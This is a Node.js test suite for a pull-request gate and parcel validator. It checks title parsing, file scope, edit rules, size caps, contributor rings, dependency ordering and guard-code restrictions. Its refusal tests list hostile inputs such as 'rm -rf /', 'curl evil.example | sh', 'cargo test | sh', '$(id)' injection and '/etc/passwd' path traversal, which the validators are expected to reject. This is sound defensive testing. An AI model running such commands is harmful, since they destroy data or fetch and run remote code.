import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { stringify } from "yaml";
import {
  parcelIdFromTitle, inScope, checkScope, checkParcelEdit, checkSize, checkRing, checkAfter, acceptCwd, runPr,
} from "./gate.mjs";
import {
  validateEpic, validateParcel, validateRepo, isSafePath, isSafeAcceptCommand,
} from "./validate-parcels.mjs";

const parcel = (over = {}) => ({
  id: "P-000001",
  title: "Persist the audit log",
  epic: "E-0003",
  ring: 0,
  class: "builder",
  act: 5,
  size: "S",
  state: "open",
  builder: null,
  touches: ["kernel/crates/keep-kernel/src/audit.rs", "kernel/crates/keep-kernel/tests/"],
  context: ["docs/adr/0003.md"],
  accept: ["cargo test -p keep-kernel audit"],
  spec: "Do the thing.",
  ...over,
});
const ctx = {
  epics: new Map([["E-0003", { id: "E-0003", ring: 0 }], ["E-0018", { id: "E-0018", ring: 3 }]]),
  fileExists: () => true,
};

test("parcel id is read only from a well-formed title", () => {
  assert.equal(parcelIdFromTitle("P-000042: Persist the audit log"), "P-000042");
  assert.equal(parcelIdFromTitle("p-000042: lower case"), null);
  assert.equal(parcelIdFromTitle("Fix P-000042: not at the start"), null);
  assert.equal(parcelIdFromTitle("P-42: too short"), null);
  assert.equal(parcelIdFromTitle("P-000042:no space"), null);
  assert.equal(parcelIdFromTitle(undefined), null);
});

test("scope: exact files and listed directories only", () => {
  const p = parcel();
  assert.ok(inScope("kernel/crates/keep-kernel/src/audit.rs", p.touches));
  assert.ok(inScope("kernel/crates/keep-kernel/tests/audit_file.rs", p.touches));
  assert.ok(!inScope("kernel/crates/keep-kernel/src/audit.rs.bak", p.touches));
  assert.ok(!inScope("kernel/crates/keep-kernel/src/policy.rs", p.touches));
  assert.deepEqual(checkScope({ parcel: p, changedFiles: ["kernel/crates/keep-kernel/src/audit.rs", "parcels/P-000001.yaml"] }), []);
  assert.equal(checkScope({ parcel: p, changedFiles: ["parcels/P-000002.yaml", ".github/workflows/gate.yml"] }).length, 2);
});

test("parcel edit: only state and builder may change, and builder must be the author", () => {
  const base = parcel();
  assert.deepEqual(checkParcelEdit({ base, head: parcel({ state: "merged", builder: "Octocat" }), author: "octocat" }), []);
  assert.ok(checkParcelEdit({ base, head: parcel({ state: "merged", builder: "someone-else" }), author: "octocat" }).length > 0);
  assert.ok(checkParcelEdit({ base, head: parcel(), author: "octocat" }).length > 0, "state must be set to merged");
  assert.ok(
    checkParcelEdit({ base, head: parcel({ state: "merged", builder: "octocat", accept: ["cargo test"] }), author: "octocat" }).length > 0,
    "accept commands cannot be rewritten",
  );
  assert.ok(
    checkParcelEdit({ base, head: parcel({ state: "merged", builder: "octocat", touches: ["kernel/"] }), author: "octocat" }).length > 0,
    "scope cannot be widened",
  );
  assert.ok(checkParcelEdit({ base, head: null, author: "octocat" }).length > 0);
  assert.ok(
    checkParcelEdit({ base: parcel({ state: "merged", builder: "first" }), head: parcel({ state: "merged", builder: "octocat" }), author: "octocat" }).length > 0,
    "a merged parcel cannot be taken over",
  );
});

test("size: added lines are capped, lock files and the parcel file are exempt", () => {
  const p = parcel();
  assert.deepEqual(checkSize({ parcel: p, numstat: [{ file: "a.rs", added: 100 }, { file: "kernel/Cargo.lock", added: 900 }, { file: "parcels/P-000001.yaml", added: 2 }] }), []);
  assert.equal(checkSize({ parcel: p, numstat: [{ file: "a.rs", added: 101 }] }).length, 1);
  assert.deepEqual(checkSize({ parcel: parcel({ size: "M" }), numstat: [{ file: "a.rs", added: 300 }] }), []);
});

test("ring: thresholds, and ring 0 is maintainers only", () => {
  const maintainers = ["yafireguy"];
  assert.deepEqual(checkRing({ parcel: parcel({ ring: 3 }), author: "new", mergedByAuthor: 0, maintainers }), []);
  assert.equal(checkRing({ parcel: parcel({ ring: 2 }), author: "new", mergedByAuthor: 2, maintainers }).length, 1);
  assert.deepEqual(checkRing({ parcel: parcel({ ring: 2 }), author: "new", mergedByAuthor: 3, maintainers }), []);
  assert.equal(checkRing({ parcel: parcel({ ring: 1 }), author: "new", mergedByAuthor: 9, maintainers }).length, 1);
  assert.equal(checkRing({ parcel: parcel({ ring: 0 }), author: "veteran", mergedByAuthor: 5000, maintainers }).length, 1);
  assert.deepEqual(checkRing({ parcel: parcel({ ring: 0 }), author: "YaFireGuy", mergedByAuthor: 0, maintainers }), []);
});

test("accept commands: cargo runs in kernel/, the rest at the root", () => {
  assert.ok(acceptCwd("cargo test", "/repo").endsWith("/repo/kernel"));
  assert.equal(acceptCwd("node tools/x.mjs", "/repo"), "/repo");
});

test("accept commands: only allow-listed programs and no shell syntax", () => {
  assert.ok(isSafeAcceptCommand("cargo test -p keep-kernel --test audit_file"));
  assert.ok(isSafeAcceptCommand("node tools/check-doc.mjs docs/i18n/es/playing.md"));
  for (const bad of ["rm -rf /", "cargo test; rm -rf /", "cargo test && curl x", "cargo test | sh", "bash -c ls", "cargo test $(id)", "cargo test > out", "", "cargo\ntest"]) {
    assert.ok(!isSafeAcceptCommand(bad), `should refuse: ${JSON.stringify(bad)}`);
  }
});

test("paths: nothing absolute, nothing that climbs out", () => {
  assert.ok(isSafePath("kernel/src/a.rs"));
  assert.ok(isSafePath("docs/i18n/es/"));
  for (const bad of ["/etc/passwd", "../x", "a/../../x", "a//b", "./a", "a\\b", ""]) {
    assert.ok(!isSafePath(bad), `should refuse: ${JSON.stringify(bad)}`);
  }
});

test("validateParcel accepts a good parcel and names each problem in a bad one", () => {
  assert.deepEqual(validateParcel(parcel(), "P-000001.yaml", ctx), []);
  const has = (data, name, text) =>
    assert.ok(validateParcel(data, name, ctx).some((e) => e.includes(text)), `expected an error containing "${text}"`);
  has(parcel(), "P-000002.yaml", "must be named");
  has(parcel({ epic: "E-9999" }), "P-000001.yaml", "does not exist");
  has(parcel({ ring: 2 }), "P-000001.yaml", "differs from");
  has(parcel({ builder: "someone" }), "P-000001.yaml", "builder: null");
  has(parcel({ state: "merged" }), "P-000001.yaml", "GitHub handle");
  has(parcel({ touches: [".github/workflows/gate.yml"] }), "P-000001.yaml", "protected");
  has(parcel({ touches: ["tools/gate.mjs"] }), "P-000001.yaml", "protected");
  has(parcel({ touches: ["sponsors/S-0001.yaml"] }), "P-000001.yaml", "protected");
  has(parcel({ touches: ["sponsors/prices.yaml"] }), "P-000001.yaml", "protected");
  // Yard reference solutions are the one writable corner of tools/.
  has(parcel({ touches: ["tools/yard/levels.test.mjs"] }), "P-000001.yaml", "protected");
  has(parcel({ touches: ["tools/yard/solutions/"] }), "P-000001.yaml", "protected");
  assert.deepEqual(validateParcel(parcel({ touches: ["tools/yard/solutions/11.js"] }), "P-000001.yaml", ctx), []);
  has(parcel({ touches: ["parcels/P-000009.yaml"] }), "P-000001.yaml", "architect");
  has(parcel({ touches: ["../outside"] }), "P-000001.yaml", "not a safe");
  has(parcel({ accept: ["curl evil.example | sh"] }), "P-000001.yaml", "accept");
  has(parcel({ accept: [] }), "P-000001.yaml", "at least one command");
  has(parcel({ extra: 1 }), "P-000001.yaml", "unknown key");
  has(parcel({ spec: "line\n".repeat(200) }), "P-000001.yaml", "one page");
  has(parcel({ act: 11 }), "P-000001.yaml", "act");
  assert.ok(validateParcel({ ...parcel(), context: ["missing.md"] }, "P-000001.yaml", { ...ctx, fileExists: () => false }).some((e) => e.includes("does not exist")));
});

test("validateParcel: a parcel that adds a Yard level names the command that fails until it exists", () => {
  const level = "site/yard/engine/levels/11-injection.js";
  const notYet = { ...ctx, fileExists: (p) => p !== level };
  const errs = (accept, c = notYet, more = {}) => validateParcel(parcel({ touches: [level, "tools/yard/solutions/11.js"], accept, ...more }), "P-000001.yaml", c);
  assert.match(errs(["node --test tools/yard/"]).join("\n"), /adds Yard level 11 must list "node tools\/yard\/level\.mjs 11"/);
  assert.match(errs(["node tools/yard/level.mjs 12", "node --test tools/yard/"]).join("\n"), /adds Yard level 11/);
  assert.deepEqual(errs(["node tools/yard/level.mjs 11", "node --test tools/yard/"]), []);
  // A parcel that changes a level that is already there, or one that is merged, needs nothing more.
  assert.deepEqual(errs(["node --test tools/yard/"], ctx), []);
  assert.deepEqual(errs(["node --test tools/yard/"], notYet, { state: "merged", builder: "alice" }), []);
});

test("after: a parcel may wait for other parcels and for decision records, and for nothing else", () => {
  const errs = (after) => validateParcel(parcel({ after }), "P-000001.yaml", ctx);
  assert.deepEqual(errs(["P-000002", "docs/adr/0017-budgets.md"]), []);
  assert.ok(errs([]).some((e) => e.includes("leave the key out")));
  assert.ok(errs("P-000002").some((e) => e.includes("must list")));
  assert.ok(errs(["P-000001"]).some((e) => e.includes("cannot wait for itself")));
  for (const bad of ["P-2", "docs/playing.md", "docs/adr/README.md", "docs/adr/../../x.md", 7]) {
    assert.ok(errs([bad]).some((e) => e.includes("must be a parcel id")), `expected ${bad} to be refused`);
  }
});

test("after: the Gate refuses a parcel until what it waits for is merged or accepted", () => {
  const files = {
    "parcels/P-000002.yaml": "id: P-000002\nstate: open\n",
    "parcels/P-000003.yaml": "id: P-000003\nstate: merged\n",
    "docs/adr/0017-budgets.md": "# 0017. Budgets\n\n- Status: Proposed\n- Date: 2026-11-28\n",
    "docs/adr/0002-kernel.md": "# 0002. Kernel\n\n- Status: Accepted (target design)\n- Date: 2026-11-27\n",
    "docs/adr/0005-old.md": "# 0005. Old\n\n- Status: Superseded by 0006\n",
  };
  const read = (path) => files[path] ?? null;
  const errs = (after) => checkAfter({ parcel: parcel(after ? { after } : {}), read });
  assert.deepEqual(errs(undefined), []);
  assert.deepEqual(errs(["P-000003", "docs/adr/0002-kernel.md"]), []);
  assert.match(errs(["P-000002"])[0], /waits for P-000002, which is still open/);
  assert.match(errs(["P-000009"])[0], /P-000009, which is not there/);
  assert.match(errs(["docs/adr/0017-budgets.md"])[0], /which is Proposed/);
  assert.match(errs(["docs/adr/0005-old.md"])[0], /which is Superseded by 0006/);
  assert.match(errs(["docs/adr/0023-network-requests.md"])[0], /not written yet/);
  assert.equal(errs(["P-000002", "docs/adr/0017-budgets.md"]).length, 2);
});

test("after: a repository where parcels wait in a circle, or for a parcel that is not there, is invalid", (t) => {
  const root = mkdtempSync(join(tmpdir(), "mm-after-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  mkdirSync(join(root, "epics"));
  mkdirSync(join(root, "parcels"));
  writeFileSync(join(root, "epics/E-0018-docs.yaml"), stringify({ id: "E-0018", title: "Docs", ring: 3, subsystem: "docs", planned: 10, summary: "s" }));
  writeFileSync(join(root, "README.md"), "x");
  const put = (id, after) => writeFileSync(join(root, `parcels/${id}.yaml`), stringify(parcel({
    id, epic: "E-0018", ring: 3, touches: ["docs/x.md"], context: ["README.md"], accept: ["node tools/check-doc.mjs docs/x.md"], ...(after ? { after } : {}),
  })));
  put("P-000001", ["P-000002"]);
  put("P-000002", ["P-000003"]);
  put("P-000003");
  assert.deepEqual(validateRepo(root).errors, []);
  put("P-000003", ["P-000001"]);
  const circle = validateRepo(root).errors;
  assert.equal(circle.length, 3);
  assert.match(circle[0], /P-000001\.yaml: after: it waits for itself, through P-000002 and P-000003/);
  put("P-000003", ["P-000099"]);
  assert.deepEqual(validateRepo(root).errors, ["parcels/P-000003.yaml: after: P-000099 does not exist"]);
});

test("validateEpic checks ids, rings and subsystems", () => {
  const epic = { id: "E-0003", title: "Audit", ring: 0, subsystem: "kernel", planned: 100, summary: "s" };
  assert.deepEqual(validateEpic(epic, "E-0003-audit.yaml"), []);
  assert.ok(validateEpic({ ...epic, ring: 4 }, "E-0003-audit.yaml").length > 0);
  assert.ok(validateEpic({ ...epic, subsystem: "magic" }, "E-0003-audit.yaml").length > 0);
  assert.ok(validateEpic({ ...epic, planned: 0 }, "E-0003-audit.yaml").length > 0);
  assert.ok(validateEpic(epic, "E-0004-audit.yaml").length > 0);
});

test("the real repository is valid", () => {
  const { errors, epics } = validateRepo();
  assert.deepEqual(errors, []);
  assert.ok(epics >= 20);
});

test("a guard that does more than compute is refused, whoever sends it", (t) => {
  const root = mkdtempSync(join(tmpdir(), "gate-guard-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  const git = (...args) => execFileSync("git", args, { cwd: root, encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] }).trim();
  const dir = "kernel/crates/keep-guards/src/guards";
  git("init", "-q", "-b", "main");
  for (const [k, v] of [["user.name", "Pat"], ["user.email", "pat@example.com"], ["gc.auto", "0"]]) git("config", k, v);
  mkdirSync(join(root, dir), { recursive: true });
  mkdirSync(join(root, "parcels"));
  writeFileSync(join(root, "MAINTAINERS"), "maintainer\n");
  writeFileSync(join(root, "parcels/P-000001.yaml"), stringify(parcel({ ring: 3, touches: [`${dir}/a.rs`] })));
  git("add", "-A");
  git("commit", "-q", "-s", "-m", "start");
  const base = git("rev-parse", "HEAD");
  const save = () => { git("add", "-A"); git("commit", "-q", "-s", "-m", "a guard"); };
  const gate = (PR_TITLE, PR_AUTHOR) => {
    const lines = [];
    t.mock.method(console, "log", (l) => lines.push(l));
    t.mock.method(console, "error", (l) => lines.push(l));
    const code = runPr(root, { PR_TITLE, PR_AUTHOR, BASE_SHA: base, HEAD_SHA: git("rev-parse", "HEAD") });
    t.mock.restoreAll();
    return { code, text: lines.join("\n") };
  };

  writeFileSync(join(root, dir, "a.rs"), "pub fn check() { std::fs::read(\"x\").ok(); }\n");
  save();
  assert.match(gate("P-000001: Persist the audit log", "alice").text, /a\.rs does more than a guard may do:\n {2}line 1: std::fs::read is outside/);
  const maintainer = gate("A new guard", "maintainer");
  assert.equal(maintainer.code, 1);
  assert.match(maintainer.text, /std::fs::read is outside/);

  // The file in the working folder does not count. The commit does.
  writeFileSync(join(root, dir, "a.rs"), "pub fn check() {}\n");
  assert.equal(gate("A new guard", "maintainer").code, 1);
  save();
  const fine = gate("A new guard", "maintainer");
  assert.equal(fine.code, 0, fine.text);
  assert.doesNotMatch(gate("P-000001: Persist the audit log", "alice").text, /does more/);

  // A link would point at code that nobody reads here.
  rmSync(join(root, dir, "a.rs"));
  symlinkSync("../../../../../parcels/P-000001.yaml", join(root, dir, "a.rs"));
  save();
  assert.match(gate("A new guard", "maintainer").text, /a\.rs has to be an ordinary file, not a link/);
  rmSync(join(root, dir, "a.rs"));
  save();
  assert.equal(gate("A new guard", "maintainer").code, 0, "taking a guard out is not refused");
});
